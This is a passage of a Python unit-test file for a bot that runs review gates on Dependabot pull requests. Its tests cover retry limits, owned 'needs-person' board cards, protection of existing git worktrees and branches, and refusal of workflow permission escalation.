            first, _ = bot.attempt("o/r", str(self.local), 8, head, "cursor/b", "t", lane=bot.GENERAL, last_activity=0.0)
            second, why = bot.attempt("o/r", str(self.local), 8, head, "cursor/b", "t", lane=bot.GENERAL, last_activity=0.0)
            third, _ = bot.attempt("o/r", str(self.local), 8, head, "cursor/b", "t", lane=bot.GENERAL, last_activity=0.0)
        self.assertEqual((first, second, third), ("needs-person", "done-before", "done-before"))
        gate.assert_not_called()
        self.assertEqual(card.call_count, 2)
        self.assertEqual(card.call_args.args[2], "todo")
        self.assertIn("board card updated", why)

    def test_lost_third_failure_card_is_retried_without_rerunning_the_gate(self):
        # The card is raised only when the third failure hands the head to a person. If
        # that card is neither delivered nor queued, the next run sends it again and does
        # not run the gate a fourth time.
        head = self.branch("dependabot/a", wf(NEW))
        with mock.patch.object(bot, "_run_gate", return_value=("failed", "lane down")) as gate, \
                mock.patch.object(bot, "board_card", side_effect=[
                    (False, "NOT queued"), (True, "queued")]) as card:
            results = [bot.attempt("o/r", str(self.local), 7, head, "dependabot/a", "t")[0]
                       for _ in range(4)]
        self.assertEqual(results, ["failed", "failed", "needs-person", "done-before"])
        self.assertEqual(gate.call_count, 3)
        self.assertEqual(card.call_count, 2)
        self.assertEqual(card.call_args.args[2], "todo")
        self.assertIn("lane down", card.call_args.args[3])

    def test_existing_worktree_is_left_alone(self):
        # Codex review of b34a011 (P1): a forced remove of a worktree this run did not create
        # erased its uncommitted files.
        head = self.branch("dependabot/a", wf(NEW))
        tag = f"r-7-{head[:8]}"
        with tempfile.TemporaryDirectory() as tmp, \
                mock.patch.object(bot, "WORKTREES", Path(tmp)), \
                mock.patch.object(bot, "STATE", Path(tmp) / "state"):
            wt = Path(tmp) / f"bot-receipt-{tag}"
            sh(self.local, "git", "worktree", "add", "-q", "--detach", str(wt), head)
            (wt / "unsaved.txt").write_text("keep me\n")
            result, why = bot._run_gate("o/r", str(self.local), 7, head, "dependabot/a", "t", head, "actions")
            self.assertEqual(result, "failed")
            self.assertIn("already exists", why)
            self.assertEqual((wt / "unsaved.txt").read_text(), "keep me\n")

    def test_existing_local_branch_is_never_reset(self):
        # Codex review of aa6ced6 (P1): `worktree add -B` moved an existing branch and lost its commit.
        head = self.branch("dependabot/a", wf(NEW))
        sh(self.local, "git", "branch", f"bot-receipt/7-{head[:8]}", "main")
        before = subprocess.run(["git", "rev-parse", f"bot-receipt/7-{head[:8]}"], cwd=self.local,
                                capture_output=True, text=True, check=True).stdout
        with tempfile.TemporaryDirectory() as tmp, \
                mock.patch.object(bot, "WORKTREES", Path(tmp)), \
                mock.patch.object(bot, "STATE", Path(tmp) / "state"):
            result, why = bot._run_gate("o/r", str(self.local), 7, head, "dependabot/a", "t", head, "actions")
        self.assertEqual(result, "failed")
        self.assertIn("already exists", why)
        after = subprocess.run(["git", "rev-parse", f"bot-receipt/7-{head[:8]}"], cwd=self.local,
                               capture_output=True, text=True)
        self.assertEqual(after.stdout, before)

    def test_unwritable_worktree_root_is_refused_up_front(self):
        # 16/11/2026: ~/.claude-worktrees was read-only on the MacBook and the lane died mid-run
        # at the worktree step with a bare "Permission denied".
        head = self.branch("dependabot/a", wf(NEW))
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "ro"
            root.mkdir()
            root.chmod(0o555)
            try:
                if os.access(root, os.W_OK):
                    self.skipTest("running as a user that ignores directory permissions")
                with mock.patch.object(bot, "WORKTREES", root), \
                        mock.patch.object(bot, "STATE", Path(tmp) / "state"):
                    result, why = bot._run_gate("o/r", str(self.local), 7, head, "dependabot/a", "t", head, "actions")
            finally:
                root.chmod(0o755)
            self.assertEqual(result, "failed")
            self.assertIn("not writable", why)
            self.assertIn("BOT_RECEIPT_WORKTREES", why)
            self.assertFalse((Path(tmp) / "state").exists(), "refusal must precede any work")

    def test_override_env_names_the_worktree_root(self):
        with tempfile.TemporaryDirectory() as tmp, \
                mock.patch.dict(os.environ, {"BOT_RECEIPT_WORKTREES": tmp}):
            fresh = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(fresh)
            self.assertEqual(fresh.WORKTREES, Path(tmp))

    def test_check_diff_is_the_bound_test(self):
        good = self.branch("dependabot/a", wf(NEW))
        sh(self.local, "git", "checkout", "-q", good)
        ok = subprocess.run([bot.sys.executable, str(ROOT / "scripts/bot_receipt.py"), "check-diff"],
                            cwd=self.local, capture_output=True, text=True)
        self.assertEqual(ok.returncode, 0, ok.stdout + ok.stderr)
        self.branch("dependabot/c", wf(NEW).replace("contents: read", "contents: write"))
        bad = subprocess.run([bot.sys.executable, str(ROOT / "scripts/bot_receipt.py"), "check-diff"],
                             cwd=self.local, capture_output=True, text=True)
        self.assertEqual(bad.returncode, 1, bad.stdout)
        self.assertIn("BOT_DIFF_REFUSED", bad.stdout)

    def test_bom_prefixed_codex_pass_report_still_publishes(self):
        # Board LIB-REVIEW-BOM-REGRESSED: a Codex report written with a UTF-8 BOM must be read the
        # way the gate reads it (utf-8-sig). Before the fix this raised JSONDecodeError and failed closed.
        head = self.branch("dependabot/a", wf(NEW))
        real_run = bot.run

        def fake_run(cmd, cwd=None, env=None, timeout=None):
            if cmd[0] == bot.sys.executable and str(bot.REVIEW) in cmd:
                out = Path(cmd[cmd.index("--out") + 1])
                out.write_bytes(b"\xef\xbb\xbf" + json.dumps({"verdict": "PASS", "blocking_findings": []}).encode())
                return subprocess.CompletedProcess(cmd, 0, "", "")
            if cmd[0] == bot.sys.executable and str(bot.GATE) in cmd:
                return subprocess.CompletedProcess(cmd, 0, "", "")
            return real_run(cmd, cwd=cwd, env=env, timeout=timeout)

        with tempfile.TemporaryDirectory() as tmp, \
                mock.patch.object(bot, "WORKTREES", Path(tmp)), \
                mock.patch.object(bot, "STATE", Path(tmp) / "state"), \
                mock.patch.object(bot, "run", side_effect=fake_run):
            result, why = bot._run_gate("o/r", str(self.local), 7, head, "dependabot/a", "t", head, "actions")
        self.assertEqual(result, "published", why)


class NeedsPersonNamesAnOwner(RealRepoCase):
    """UNI-3660: six refused Dependabot PRs sat unmergeable because no person was assigned.

    The card named its owner only inside the note text. The board's readers (sot_hook.py,
    orchestrator.py, ops_board.py on the machines) route on the `owner` field, so the card
    belonged to nobody. The lane runs on the MacBook, so every needs-person card it raises
    is owned by the MacBook lead."""

    def cards_for(self, branch, extra=None, gate=None, runs=1, lane="bot"):
        head = self.branch(branch, wf(NEW), extra)
        sent = []
        with mock.patch.object(bot.board_outbox, "send_ok",
                               side_effect=lambda card: (sent.append(card), (True, "board stub"))[1]), \
                mock.patch.object(bot, "QUIET_S", 0), \
                mock.patch.object(bot, "_run_gate", return_value=gate):
            results = [bot.attempt("o/r", str(self.local), 7, head, branch, "t", lane=lane, last_activity=0.0)[0]
                       for _ in range(runs)]
        self.assertEqual(results[-1], "needs-person")
        return sent

    def assert_one_owned_card(self, sent):
        self.assertEqual(len(sent), 1)
        self.assertEqual(sent[0]["status"], "todo")
        self.assertEqual(sent[0].get("owner"), "MacBook lead", sent[0])

    def test_reviewer_not_independent_of_the_builder(self):
        # UNI-3874: a non-pin bump now takes the general lane; the needs-person card that
        # lane raises without a review is for a PR the Codex reviewer cannot review independently.
        self.assert_one_owned_card(self.cards_for("cursor/b", {"Dockerfile": "FROM x\n"}, lane=bot.GENERAL))

    def test_third_lane_failure(self):
        self.assert_one_owned_card(self.cards_for("dependabot/a", gate=("failed", "lane down"), runs=3))

    def test_reviewer_fail(self):
        self.assert_one_owned_card(self.cards_for(
            "dependabot/a", gate=("needs-person", "reviewer codex FAIL, 1 blocking: pin is a tag")))


if __name__ == "__main__":
    unittest.main()
